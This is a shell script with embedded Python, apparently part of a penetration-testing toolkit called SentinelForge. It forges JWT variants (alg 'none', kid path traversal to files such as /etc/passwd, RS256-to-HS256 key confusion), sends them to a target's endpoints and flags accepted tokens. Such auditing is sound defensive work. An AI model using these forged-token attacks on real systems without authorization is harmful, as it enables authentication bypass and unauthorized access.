#!/usr/bin/env bash
# /* Copyright © Devin B. Royal. All Rights Reserved. | Status: Active Engineering */

set -euo pipefail
IFS=$'\n\t'
export SENTINELFORGE_ROOT="$HOME/sentinelforge"
source "$HOME/sentinelforge/lib/core.sh"
sf_load_env "$HOME/sentinelforge/.env"
sf_mkdirs
sf_require_authorized_target

AUTH_OUT="$HOME/sentinelforge/raw_data/auth/auth_forge_results.json"
TOKEN_INPUT="$HOME/sentinelforge/config/tokens.txt"
ENDPOINT_INPUT="$HOME/sentinelforge/config/auth_endpoints.txt"
touch "$TOKEN_INPUT" "$ENDPOINT_INPUT"

python3 - "$TOKEN_INPUT" "$ENDPOINT_INPUT" "$AUTH_OUT" <<'PY'
import base64, hashlib, hmac, json, os, sys, time, urllib.error, urllib.request
from urllib.parse import urljoin

token_file, endpoint_file, out_file = sys.argv[1:]
target_url = os.environ.get("TARGET_URL", "").rstrip("/")
timeout = int(os.environ.get("AUTH_FORGE_TIMEOUT", "8"))
max_tests = int(os.environ.get("AUTH_FORGE_MAX_TESTS", "50"))

def b64u_decode(value):
    return base64.urlsafe_b64decode((value + ("=" * (-len(value) % 4))).encode())

def b64u_encode(raw):
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")

def decode_jwt(token):
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("not a compact JWT")
    return json.loads(b64u_decode(parts[0])), json.loads(b64u_decode(parts[1])), parts

def unsigned_none_variant(header, payload):
    h = dict(header); h["alg"] = "none"
    return b64u_encode(json.dumps(h, separators=(",", ":")).encode()) + "." + b64u_encode(json.dumps(payload, separators=(",", ":")).encode()) + "."

def kid_variants(header, payload):
    out = []
    for kid in ["../../../../dev/null", "../../../../etc/passwd", "/dev/null", "file:///dev/null"]:
        h = dict(header); h["kid"] = kid; h.setdefault("alg", header.get("alg", "HS256"))
        out.append((kid, b64u_encode(json.dumps(h, separators=(",", ":")).encode()) + "." + b64u_encode(json.dumps(payload, separators=(",", ":")).encode()) + "."))
    return out

def hs256_confusion_variant(header, payload):
    material = os.environ.get("AUTH_FORGE_PUBLIC_KEY_MATERIAL", "")
    if not material:
        return None
    h = dict(header); h["alg"] = "HS256"
    signing_input = b64u_encode(json.dumps(h, separators=(",", ":")).encode()) + "." + b64u_encode(json.dumps(payload, separators=(",", ":")).encode())
    return signing_input + "." + b64u_encode(hmac.new(material.encode(), signing_input.encode(), hashlib.sha256).digest())

def probe(endpoint, token):
    url = endpoint if endpoint.startswith("http") else urljoin(target_url + "/", endpoint.lstrip("/"))
    req = urllib.request.Request(url, headers={"Authorization": f"Bearer {token}", "User-Agent": "SentinelForge-Authorized-Audit"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            body = resp.read(512).decode("utf-8", errors="replace")
            return {"url": url, "status": resp.status, "length": len(body), "body_sample": body[:200]}
    except urllib.error.HTTPError as exc:
        body = exc.read(512).decode("utf-8", errors="replace")
        return {"url": url, "status": exc.code, "length": len(body), "body_sample": body[:200]}
    except Exception as exc:
        return {"url": url, "error": type(exc).__name__, "detail": str(exc)[:300]}

tokens = [l.strip() for l in open(token_file, encoding="utf-8", errors="replace") if l.strip() and not l.startswith("#")]
endpoints = [l.strip() for l in open(endpoint_file, encoding="utf-8", errors="replace") if l.strip() and not l.startswith("#")] or ["/"]
results, count = [], 0
for token in tokens:
    try:
        header, payload, _ = decode_jwt(token)
    except Exception as exc:
        results.append({"type": "parse_error", "detail": str(exc)})
        continue
    variants = [{"attack_class": "jwt_none_alg_acceptance_check", "token": unsigned_none_variant(header, payload)}]
    for kid, vt in kid_variants(header, payload):
        variants.append({"attack_class": "jwt_kid_path_handling_check", "kid": kid, "token": vt})
    hs = hs256_confusion_variant(header, payload)
    if hs:
        variants.append({"attack_class": "jwt_rs256_hs256_confusion_check", "token": hs})
    for endpoint in endpoints:
        for variant in variants:
            if count >= max_tests:
                break
            p = probe(endpoint, variant["token"])
            redacted = dict(variant)
            redacted["token_sha256"] = hashlib.sha256(variant["token"].encode()).hexdigest()
            redacted.pop("token", None)
            results.append({"time": int(time.time()), "endpoint": endpoint, "variant": redacted, "probe": p})
            count += 1
with open(out_file, "w", encoding="utf-8") as f:
    json.dump({"results": results, "count": len(results)}, f, indent=2, sort_keys=True)
PY

risk_count="$(python3 - "$AUTH_OUT" <<'PY'
import json, sys
data = json.load(open(sys.argv[1], encoding="utf-8"))
print(sum(1 for item in data.get("results", []) if isinstance(item.get("probe", {}).get("status"), int) and item["probe"]["status"] < 400))
PY
)"
if [[ "$risk_count" -gt 0 ]]; then
  sf_finding "auth_forge" "high" "possible JWT/OAuth protocol weakness" "$risk_count altered-token probes returned non-error responses"
else
  sf_finding "auth_forge" "low" "auth protocol stress completed" "$AUTH_OUT"
fi

# /* Copyright © Devin B. Royal. All Rights Reserved. | Status: Active Engineering */
